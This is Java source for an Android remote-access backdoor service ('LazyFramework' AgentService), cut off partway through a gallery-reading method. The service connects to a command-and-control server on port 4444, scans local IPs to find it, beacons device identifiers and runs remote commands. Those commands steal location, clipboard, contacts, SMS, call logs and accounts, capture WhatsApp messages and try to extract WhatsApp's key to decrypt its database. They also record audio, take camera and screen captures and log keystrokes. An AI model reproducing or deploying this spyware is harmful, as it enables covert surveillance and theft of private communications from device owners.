package com.lazyframework.backdoor;

// ==================== ANDROID IMPORTS ====================
import android.Manifest;
import android.annotation.SuppressLint;
import android.app.Service;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.WallpaperManager;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.PackageInfo;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.ImageFormat;
import android.graphics.PixelFormat;
import android.hardware.Camera;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.location.Location;
import android.location.LocationManager;
import android.media.ExifInterface;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Looper;
import android.os.StatFs;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.provider.Telephony;
import android.accounts.Account;
import android.accounts.AccountManager;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;

// ==================== JAVA IO IMPORTS ====================
import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.PrintWriter;

// ==================== JAVA NET IMPORTS ====================
import java.net.HttpURLConnection;
import java.net.Socket;
import java.net.InetSocketAddress;
import java.net.URL;

// ==================== JAVA NIO IMPORTS ====================
import java.nio.ByteBuffer;

// ==================== JAVA UTIL IMPORTS ====================
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.zip.GZIPInputStream;

// ==================== JSON IMPORTS ====================
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class AgentService extends Service {
    private static final String TAG = "LazyFramework";
    private static String C2_HOST = "192.168.1.8";
    private static int C2_PORT = 4444;
    private static final String CHANNEL_ID = "agent_channel";

    // ==================== SOCKET ====================
    private Socket socket;
    private PrintWriter out;
    private BufferedReader in;
    private AtomicBoolean isRunning = new AtomicBoolean(true);
    private AtomicBoolean isConnected = new AtomicBoolean(false);
    private Handler mainHandler;
    private HandlerThread backgroundThread;
    private Handler backgroundHandler;

    // ==================== THREAD POOLS ====================
    private ExecutorService commandExecutor = Executors.newFixedThreadPool(3);
    private ExecutorService responseExecutor = Executors.newSingleThreadExecutor();

    // ==================== CACHE ====================
    private Map<String, Boolean> permissionCache = new HashMap<>();
    private long lastPermissionCacheClear = 0;
    private static final long PERMISSION_CACHE_TTL = 60000;

    // ==================== MEDIA & INPUT ====================
    private MediaRecorder mediaRecorder;
    private String audioFilePath;
    private boolean isRecording = false;
    private StringBuilder keyLogs = new StringBuilder();
    private boolean isKeylogging = false;
    private String currentCommandId = null;
    private String lastKeylogApp = "unknown";

    // ==================== CAMERA ====================
    private Camera camera;
    private boolean isCameraReady = false;
    private static final int CAMERA_SNAPSHOT_DELAY = 500;

    // ==================== SCREENSHOT ====================
    private MediaProjectionManager projectionManager;
    private MediaProjection mediaProjection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private boolean isScreenCapturing = false;
    private static final int SCREENSHOT_DELAY = 500;

    // ==================== WHATSAPP ====================
    private StringBuilder whatsappMessages = new StringBuilder();
    private boolean isWhatsAppCapturing = false;
    private static final int MAX_WA_MESSAGES = 10000;
    private static final String WHATSAPP_PACKAGE = "com.whatsapp";
    private static final String WHATSAPP_BUSINESS_PACKAGE = "com.whatsapp.w4b";
    private byte[] cachedWhatsAppKey = null;
    private boolean isRooted = false;

    // ==================== SCREEN MIRROR ====================
    private ScreenMirrorHelper screenMirrorHelper;
    private boolean isMirrorRequestPending = false;
    private long mirrorRequestTime = 0;
    private static final long MIRROR_TIMEOUT = 30000;
    private BroadcastReceiver mirrorReceiver;

    // ==================== LIFECYCLE ====================

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "🚀 Agent created");
        loadConfig();

        mainHandler = new Handler(Looper.getMainLooper());

        createNotificationChannel();
        startForegroundService();

        backgroundThread = new HandlerThread("AgentThread");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());

        NotificationListener.setAgentService(this);
        KeyloggerHelper.setAgentService(this);

        // Initialize screen mirror helper
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                screenMirrorHelper = new ScreenMirrorHelper();
                screenMirrorHelper.onCreate(this);
                ScreenMirrorHelper.setAgentService(this);
                Log.d(TAG, "✅ ScreenMirrorHelper initialized");
            } catch (Exception e) {
                Log.e(TAG, "ScreenMirrorHelper init error: " + e.getMessage());
            }
        }

        projectionManager = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        isRooted = checkRoot();
        Log.d(TAG, "🔓 Root status: " + (isRooted ? "ROOTED" : "NOT ROOTED"));

        // Register broadcast receiver for mirror events
        registerMirrorReceiver();

        mainHandler.postDelayed(() -> {
            Log.d(TAG, "📡 Connecting to C2...");
            connectToC2();
        }, 1000);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Agent Service",
                    NotificationManager.IMPORTANCE_LOW
            );
            channel.setDescription("LazyFramework Agent Service");
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    private void startForegroundService() {
        try {
            Notification notification = getNotification("Starting...");

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                startForeground(1, notification,
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(1, notification,
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(1, notification);
            }
            Log.d(TAG, "✅ Foreground service started");
        } catch (Exception e) {
            Log.e(TAG, "❌ Foreground error: " + e.getMessage());
            try {
                startForeground(1, getNotification("Starting..."));
            } catch (Exception e2) {
                Log.e(TAG, "❌ Fallback foreground failed: " + e2.getMessage());
            }
        }
    }

    private Notification getNotification(String text) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            return new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("LazyFramework Agent")
                    .setContentText(text)
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .setPriority(Notification.PRIORITY_LOW)
                    .build();
        } else {
            return new Notification.Builder(this)
                    .setContentTitle("LazyFramework Agent")
                    .setContentText(text)
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();
        }
    }

    // ==================== BROADCAST RECEIVER ====================

    @SuppressLint("UnspecifiedRegisterReceiverFlag")
    private void registerMirrorReceiver() {
        try {
            android.content.BroadcastReceiver receiver = new android.content.BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    String action = intent.getAction();
                    if ("com.lazyframework.MIRROR_STARTED".equals(action)) {
                        isMirrorRequestPending = false;
                        Log.d(TAG, "✅ Mirror started via broadcast");
                    } else if ("com.lazyframework.MIRROR_STOPPED".equals(action)) {
                        Log.d(TAG, "⏹️ Mirror stopped via broadcast");
                    } else if ("com.lazyframework.MIRROR_ERROR".equals(action)) {
                        String error = intent.getStringExtra("error");
                        Log.e(TAG, "❌ Mirror error: " + error);
                        isMirrorRequestPending = false;
                    }
                }
            };

            IntentFilter filter = new IntentFilter();
            filter.addAction("com.lazyframework.MIRROR_STARTED");
            filter.addAction("com.lazyframework.MIRROR_STOPPED");
            filter.addAction("com.lazyframework.MIRROR_ERROR");
            registerReceiver(receiver, filter);
        } catch (Exception e) {
            Log.e(TAG, "Register receiver error: " + e.getMessage());
        }
    }

    // ==================== CONFIG LOADING ====================

    private void loadConfig() {
        try {
            SharedPreferences prefs = getSharedPreferences("LazyFramework", Context.MODE_PRIVATE);

            String savedHost = prefs.getString("C2_HOST", null);
            if (savedHost != null && !savedHost.isEmpty()) {
                C2_HOST = savedHost;
                Log.d(TAG, "✅ Loaded C2_HOST from config: " + C2_HOST);
            }

            int savedPort = prefs.getInt("C2_PORT", 0);
            if (savedPort > 0) {
                C2_PORT = savedPort;
                Log.d(TAG, "✅ Loaded C2_PORT from config: " + C2_PORT);
            }

            if (savedHost == null || savedHost.isEmpty()) {
                String discovered = discoverC2Server();
                if (discovered != null) {
                    C2_HOST = discovered;
                    prefs.edit().putString("C2_HOST", discovered).apply();
                    Log.d(TAG, "✅ Discovered C2_HOST: " + C2_HOST);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Config load error: " + e.getMessage());
        }
    }

    private String discoverC2Server() {
        String[] possibleHosts = {
                "192.168.1.8",
                "192.168.1.100",
                "192.168.0.100",
                "10.0.0.1",
                "10.0.0.100",
                "192.168.43.1"
        };

        for (String host : possibleHosts) {
            try {
                Socket testSocket = new Socket();
                testSocket.connect(new InetSocketAddress(host, C2_PORT), 1500);
                testSocket.close();
                Log.d(TAG, "✅ Discovered server at: " + host);
                return host;
            } catch (Exception e) {
                // Host not reachable
            }
        }
        return null;
    }

    // ==================== CONNECT TO C2 ====================

    private void connectToC2() {
        backgroundHandler.post(() -> {
            int retryDelay = 1000;
            int maxDelay = 60000;

            while (isRunning.get() && !isConnected.get()) {
                try {
                    Log.d(TAG, "🔗 Connecting to " + C2_HOST + ":" + C2_PORT);
                    updateNotification("Connecting to " + C2_HOST + "...");

                    socket = new Socket();
                    socket.connect(new InetSocketAddress(C2_HOST, C2_PORT), 10000);
                    socket.setTcpNoDelay(true);
                    socket.setKeepAlive(true);
                    socket.setSoTimeout(30000);
                    socket.setReceiveBufferSize(65536);
                    socket.setSendBufferSize(65536);
                    socket.setReuseAddress(true);

                    out = new PrintWriter(socket.getOutputStream(), true);
                    in = new BufferedReader(new InputStreamReader(socket.getInputStream()));

                    isConnected.set(true);
                    retryDelay = 1000;
                    sendBeacon();

                    Log.d(TAG, "✅ Connected to C2!");
                    updateNotification("Connected ✓");
                    showToast("Connected to C2!");

                    listenForCommands();

                } catch (Exception e) {
                    Log.e(TAG, "❌ Connection error: " + e.getMessage());
                    isConnected.set(false);
                    closeConnection();

                    try {
                        Thread.sleep(retryDelay);
                        retryDelay = Math.min(retryDelay * 2, maxDelay);
                    } catch (InterruptedException ignored) {
                    }
                }
            }
        });
    }

    // ==================== SEND BEACON ====================

    private void sendBeacon() {
        try {
            JSONObject beacon = new JSONObject();
            beacon.put("type", "beacon");
            beacon.put("id", getAgentId());
            beacon.put("device", Build.MODEL);
            beacon.put("android", Build.VERSION.RELEASE);
            beacon.put("manufacturer", Build.MANUFACTURER);
            beacon.put("timestamp", System.currentTimeMillis());

            if (out != null) {
                out.println(beacon.toString());
                Log.d(TAG, "📡 Beacon sent");
            }
        } catch (Exception e) {
            Log.e(TAG, "Beacon error", e);
        }
    }

    private String getAgentId() {
        return Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
    }

    // ==================== LISTEN COMMANDS ====================

    private void listenForCommands() {
        backgroundHandler.post(() -> {
            try {
                String line;
                while (isRunning.get() && isConnected.get()) {
                    try {
                        line = in.readLine();
                        if (line == null) {
                            Log.w(TAG, "⚠️ Connection closed");
                            break;
                        }

                        line = line.trim();
                        if (line.isEmpty()) continue;

                        if (line.equals("PING")) {
                            if (out != null) out.println("PONG");
                            continue;
                        }
                        if (line.equals("PONG")) continue;

                        Log.d(TAG, "📨 Received: " + line);
                        final String currentLine = line;

                        commandExecutor.execute(() -> {
                            try {
                                String result = executeCommand(currentLine);
                                if (result != null && !result.isEmpty()) {
                                    sendResponse(currentLine, result);
                                }
                            } catch (Exception e) {
                                Log.e(TAG, "Async command error", e);
                            }
                        });

                    } catch (Exception e) {
                        Log.e(TAG, "❌ Read error: " + e.getMessage());
                        break;
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "❌ Listener error", e);
            }

            Log.d(TAG, "🔌 Listener stopped");
            isConnected.set(false);
            closeConnection();

            if (isRunning.get()) {
                mainHandler.postDelayed(this::connectToC2, 5000);
            }
        });
    }

    // ==================== SEND RESPONSE ====================

    private void sendResponse(String originalCommand, String result) {
        if (out == null || !isConnected.get()) {
            Log.w(TAG, "⚠️ Cannot send response");
            return;
        }

        responseExecutor.execute(() -> {
            try {
                String agentId = getAgentId();

                JSONObject response = new JSONObject();
                response.put("type", "response");
                response.put("agent_id", agentId);
                response.put("command", originalCommand.trim());
                response.put("timestamp", System.currentTimeMillis());

                if (currentCommandId != null) {
                    response.put("command_id", currentCommandId);
                    currentCommandId = null;
                }

                try {
                    JSONObject resultObj = new JSONObject(result);
                    response.put("result", resultObj);
                } catch (JSONException e) {
                    response.put("result", result);
                }

                synchronized (out) {
                    out.println(response.toString());
                    Log.d(TAG, "📤 Response sent: " + originalCommand);
                }

            } catch (Exception e) {
                Log.e(TAG, "sendResponse error", e);
            }
        });
    }

    public void sendScreenFrame(String frameData) {
        if (out != null && isConnected.get()) {
            responseExecutor.execute(() -> {
                try {
                    synchronized (out) {
                        out.println(frameData);
                        Log.d(TAG, "📸 Screen frame sent");
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Send frame error: " + e.getMessage());
                }
            });
        }
    }

    // ==================== SCREEN MIRROR COMMANDS ====================

    private String startScreenMirror() {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) {
                return errorJson("Screen mirror requires Android 5.0 or higher");
            }

            if (ScreenMirrorService.isMirroring()) {
                JSONObject result = new JSONObject();
                result.put("status", "success");
                result.put("message", "Mirror already active");
                result.put("mirror_active", true);
                return result.toString();
            }

            ScreenMirrorHelper.setAgentService(this);

            Log.d(TAG, "📸 Requesting screen mirror permission...");

            Intent intent = new Intent(this, MainActivity.class);
            intent.putExtra("action", "request_mirror_permission");
            intent.putExtra("agent_id", getAgentId());
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(intent);

            isMirrorRequestPending = true;
            mirrorRequestTime = System.currentTimeMillis();

            mainHandler.postDelayed(() -> {
                if (isMirrorRequestPending &&
                        System.currentTimeMillis() - mirrorRequestTime > MIRROR_TIMEOUT) {
                    isMirrorRequestPending = false;
                    Log.w(TAG, "⚠️ Mirror permission request timeout");
                }
            }, MIRROR_TIMEOUT);

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "Screen recording permission requested");
            result.put("note", "User must accept the permission popup");
            result.put("mirror_active", false);
            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "❌ startScreenMirror error", e);
            return errorJson(e.getMessage());
        }
    }

    private String stopScreenMirror() {
        try {
            Intent intent = new Intent(this, ScreenMirrorService.class);
            intent.putExtra("action", "STOP_MIRROR");
            stopService(intent);

            if (screenMirrorHelper != null) {
                screenMirrorHelper.stopScreenCapture();
            }

            isMirrorRequestPending = false;

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "Screen mirror stopped");
            result.put("mirror_active", false);
            return result.toString();
        } catch (Exception e) {
            Log.e(TAG, "Stop mirror error", e);
            return errorJson("Failed to stop mirror: " + e.getMessage());
        }
    }

    private String pauseScreenMirror() {
        try {
            if (screenMirrorHelper != null) {
                screenMirrorHelper.pauseCapture();
            }
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "Screen mirror paused");
            return result.toString();
        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String resumeScreenMirror() {
        try {
            if (screenMirrorHelper != null) {
                screenMirrorHelper.resumeCapture();
            }
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "Screen mirror resumed");
            return result.toString();
        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String getScreenInfo() {
        try {
            DisplayMetrics metrics = new DisplayMetrics();
            WindowManager windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
            windowManager.getDefaultDisplay().getMetrics(metrics);

            JSONObject info = new JSONObject();
            info.put("width", metrics.widthPixels);
            info.put("height", metrics.heightPixels);
            info.put("density", metrics.densityDpi);
            info.put("aspect_ratio", String.format("%.2f", (float) metrics.widthPixels / metrics.heightPixels));

            boolean isMirroring = ScreenMirrorService.isMirroring();
            info.put("mirror_active", isMirroring);
            info.put("mirror_service_running", screenMirrorHelper != null && screenMirrorHelper.isCapturing());

            return info.toString();
        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    public void onMirrorStarted() {
        isMirrorRequestPending = false;
        Log.d(TAG, "✅ Mirror started callback received");
    }

    public void onMirrorStopped() {
        Log.d(TAG, "⏹️ Mirror stopped callback received");
    }

    // ==================== COMMAND EXECUTOR ====================

    private String executeCommand(String commandLine) {
        String actualCommand = commandLine;

        try {
            JSONObject cmdJson = new JSONObject(commandLine);
            if (cmdJson.has("command")) {
                actualCommand = cmdJson.getString("command");
            }
            if (cmdJson.has("id")) {
                currentCommandId = cmdJson.getString("id");
            }
        } catch (JSONException e) {
            actualCommand = commandLine.trim();
        }

        Log.d(TAG, "⚡ Executing: " + actualCommand);
        return executeActualCommand(actualCommand);
    }

    private String executeActualCommand(String command) {
        try {
            String[] parts = command.split(" ", 2);
            String cmd = parts[0];
            String param = parts.length > 1 ? parts[1] : null;

            switch (cmd) {
                case "GET_DEVICE_INFO":
                    return getDeviceInfo();
                case "GET_LOCATION":
                    return getLocation();
                case "GET_CLIPBOARD":
                    return getClipboard();
                case "GET_INSTALLED_APPS":
                    return getInstalledApps();
                case "GET_ACCOUNTS":
                    return getDeviceAccounts();
                case "GET_GOOGLE_ACCOUNTS":
                    return getGoogleAccounts();
                case "GET_CONTACTS":
                    return getContacts();
                case "GET_SMS":
                    return getSMS();
                case "GET_CALL_LOGS":
                    return getCallLogs();
                case "GET_GALLERY":
                    return getGallery();
                case "GET_FILES_LIST":
                    return getFilesList("/sdcard");
                case "WA_INFO":
                    return getWhatsAppInfo();
                case "WA_CONTACTS":
                    return getWhatsAppContacts();
                case "WA_CAPTURE_START":
                    return startWhatsAppCapture();
                case "WA_CAPTURE_STOP":
                    return stopWhatsAppCapture();
                case "WA_CAPTURE_DUMP":
                    return dumpWhatsAppMessages();
                case "WA_CAPTURE_STATS":
                    return getWhatsAppStats();
                case "WA_CAPTURE_CLEAR":
                    return clearWhatsAppMessages();
                case "WA_BACKUP_INFO":
                    return getWhatsAppBackupInfo();
                case "WA_EXTRACT_KEY":
                    return extractWhatsAppKey();
                case "WA_DECRYPT_DB":
                    return decryptWhatsAppDatabase();
                case "RECORD_AUDIO":
                    return recordAudio();
                case "STOP_RECORDING":
                    return stopRecording();
                case "CAMERA_SNAPSHOT":
                    return captureCameraSnapshot();
                case "SCREENSHOT":
                    return captureScreenshot();
                case "SCREEN_START":
                    return startScreenMirror();
                case "SCREEN_STOP":
                    return stopScreenMirror();
                case "SCREEN_PAUSE":
                    return pauseScreenMirror();
                case "SCREEN_RESUME":
                    return resumeScreenMirror();
                case "SCREEN_INFO":
                    return getScreenInfo();
                case "SET_WALLPAPER":
                    if (param != null) {
                        if (param.startsWith("http://") || param.startsWith("https://")) {
                            return setWallpaperFromUrl(param);
                        } else {
                            return setWallpaper(param);
                        }
                    }
                    return errorJson("Image data or URL required");
                case "KEYLOG_START":
                    return startKeylogger();
                case "KEYLOG_STOP":
                    return stopKeylogger();
                case "KEYLOG_DUMP":
                    return dumpKeylogs();
                case "SHOW_TOAST":
                    showToast("Command executed!");
                    return successJson("Toast shown");
                case "HELP":
                    return getHelp();
                default:
                    JSONObject unknown = new JSONObject();
                    unknown.put("status", "unknown");
                    unknown.put("command", command);
                    unknown.put("message", "Unknown command. Type HELP");
                    return unknown.toString();
            }
        } catch (Exception e) {
            Log.e(TAG, "❌ Command error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    // ==================== PERMISSION HELPER ====================

    private boolean hasPermission(String permission) {
        if (System.currentTimeMillis() - lastPermissionCacheClear > PERMISSION_CACHE_TTL) {
            permissionCache.clear();
            lastPermissionCacheClear = System.currentTimeMillis();
        }

        if (!permissionCache.containsKey(permission)) {
            boolean granted = false;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                granted = checkSelfPermission(permission) == PackageManager.PERMISSION_GRANTED;
            }
            permissionCache.put(permission, granted);
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            return permissionCache.getOrDefault(permission, false);
        }
        return false;
    }

    // ==================== DEVICE INFORMATION METHODS ====================

    private String getDeviceInfo() {
        JSONObject info = new JSONObject();
        try {
            info.put("status", "success");
            info.put("model", Build.MODEL);
            info.put("manufacturer", Build.MANUFACTURER);
            info.put("android_version", Build.VERSION.RELEASE);
            info.put("sdk_version", Build.VERSION.SDK_INT);
            info.put("device_id", getAgentId());
            info.put("battery", getBatteryPercentage());
            info.put("is_charging", isCharging());
            info.put("total_storage", getTotalStorage());
            info.put("free_storage", getFreeStorage());
            info.put("screen_resolution", getScreenResolution());
            info.put("is_rooted", isRooted);
            info.put("timestamp", new Date().toString());
            return info.toString();
        } catch (JSONException e) {
            return errorJson(e.getMessage());
        }
    }

    private String getLocation() {
        try {
            if (!hasPermission(Manifest.permission.ACCESS_FINE_LOCATION) &&
                    !hasPermission(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("message", "Location permission not granted");
                return result.toString();
            }

            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) {
                return errorJson("LocationManager is null");
            }

            boolean isGPSEnabled = lm.isProviderEnabled(LocationManager.GPS_PROVIDER);
            boolean isNetworkEnabled = lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER);

            if (!isGPSEnabled && !isNetworkEnabled) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Location services disabled");
                return result.toString();
            }

            Location location = null;
            try {
                if (hasPermission(Manifest.permission.ACCESS_FINE_LOCATION) ||
                        hasPermission(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                    location = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                    if (location == null) {
                        location = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                    }
                }
            } catch (SecurityException e) {
                Log.e(TAG, "Security exception: " + e.getMessage());
            }

            if (location != null) {
                JSONObject loc = new JSONObject();
                loc.put("status", "success");
                loc.put("latitude", location.getLatitude());
                loc.put("longitude", location.getLongitude());
                loc.put("accuracy", location.getAccuracy());
                loc.put("provider", location.getProvider());
                loc.put("time", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date(location.getTime())));
                loc.put("maps_url", "https://maps.google.com/?q=" + location.getLatitude() + "," + location.getLongitude());
                return loc.toString();
            }

            JSONObject result = new JSONObject();
            result.put("status", "error");
            result.put("message", "Location not available");
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String getClipboard() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                ClipboardManager clipboard = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
                if (clipboard != null && clipboard.hasPrimaryClip()) {
                    ClipData.Item item = clipboard.getPrimaryClip().getItemAt(0);
                    if (item != null && item.getText() != null) {
                        JSONObject result = new JSONObject();
                        result.put("status", "success");
                        result.put("content", item.getText().toString());
                        return result.toString();
                    }
                }
            }
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("content", "Clipboard is empty");
            return result.toString();
        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String getInstalledApps() {
        JSONArray apps = new JSONArray();
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> packages = pm.getInstalledApplications(PackageManager.GET_META_DATA);

        for (ApplicationInfo appInfo : packages) {
            try {
                if ((appInfo.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                JSONObject app = new JSONObject();
                app.put("name", pm.getApplicationLabel(appInfo).toString());
                app.put("package", appInfo.packageName);
                apps.put(app);
            } catch (JSONException e) {
                Log.e(TAG, "App error", e);
            }
        }

        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", apps.length());
            result.put("data", apps);
            return result.toString();
        } catch (JSONException e) {
            return apps.toString();
        }
    }

    private String getContacts() {
        JSONArray contacts = new JSONArray();
        Cursor cursor = null;

        try {
            if (!hasPermission(Manifest.permission.READ_CONTACTS)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("message", "READ_CONTACTS permission not granted");
                return result.toString();
            }

            cursor = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER
                    },
                    null, null,
                    ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " LIMIT 100");

            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject contact = new JSONObject();
                    String name = getColumnValue(cursor, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                    String number = getColumnValue(cursor, ContactsContract.CommonDataKinds.Phone.NUMBER);
                    contact.put("name", name != null ? name : "");
                    contact.put("number", number != null ? number : "");
                    contacts.put(contact);
                } while (cursor.moveToNext());
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", contacts.length());
            result.put("data", contacts);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        } finally {
            if (cursor != null) cursor.close();
        }
    }

    private String getSMS() {
        JSONArray messages = new JSONArray();
        Cursor cursor = null;

        try {
            if (!hasPermission(Manifest.permission.READ_SMS)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("permission", "READ_SMS");
                return result.toString();
            }

            cursor = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE},
                    null, null,
                    Telephony.Sms.DATE + " DESC LIMIT 50");

            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject msg = new JSONObject();
                    String address = getColumnValue(cursor, Telephony.Sms.ADDRESS);
                    String body = getColumnValue(cursor, Telephony.Sms.BODY);
                    String date = getColumnValue(cursor, Telephony.Sms.DATE);

                    msg.put("from", address != null ? address : "");
                    msg.put("body", body != null ? body : "");
                    if (date != null) {
                        msg.put("date", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date(Long.parseLong(date))));
                    }
                    messages.put(msg);
                } while (cursor.moveToNext());
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", messages.length());
            result.put("data", messages);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        } finally {
            if (cursor != null) cursor.close();
        }
    }

    private String getCallLogs() {
        JSONArray calls = new JSONArray();
        Cursor cursor = null;

        try {
            if (!hasPermission(Manifest.permission.READ_CALL_LOG)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("permission", "READ_CALL_LOG");
                return result.toString();
            }

            cursor = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DURATION, CallLog.Calls.DATE, CallLog.Calls.TYPE},
                    null, null,
                    CallLog.Calls.DATE + " DESC LIMIT 50");

            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject call = new JSONObject();
                    String number = getColumnValue(cursor, CallLog.Calls.NUMBER);
                    String duration = getColumnValue(cursor, CallLog.Calls.DURATION);
                    String date = getColumnValue(cursor, CallLog.Calls.DATE);
                    String type = getColumnValue(cursor, CallLog.Calls.TYPE);

                    call.put("number", number != null ? number : "");
                    call.put("duration", duration != null ? duration : "");
                    call.put("type", getCallType(type));
                    if (date != null) {
                        call.put("date", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date(Long.parseLong(date))));
                    }
                    calls.put(call);
                } while (cursor.moveToNext());
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", calls.length());
            result.put("data", calls);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        } finally {
            if (cursor != null) cursor.close();
        }
    }

    private String getCallType(String type) {
        if (type == null) return "Unknown";
        try {
            int t = Integer.parseInt(type);
            switch (t) {
                case CallLog.Calls.INCOMING_TYPE:
                    return "Incoming";
                case CallLog.Calls.OUTGOING_TYPE:
                    return "Outgoing";
                case CallLog.Calls.MISSED_TYPE:
                    return "Missed";
                default:
                    return "Unknown";
            }
        } catch (NumberFormatException e) {
            return "Unknown";
        }
    }

    private String getGallery() {
        JSONArray images = new JSONArray();
        Cursor cursor = null;

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
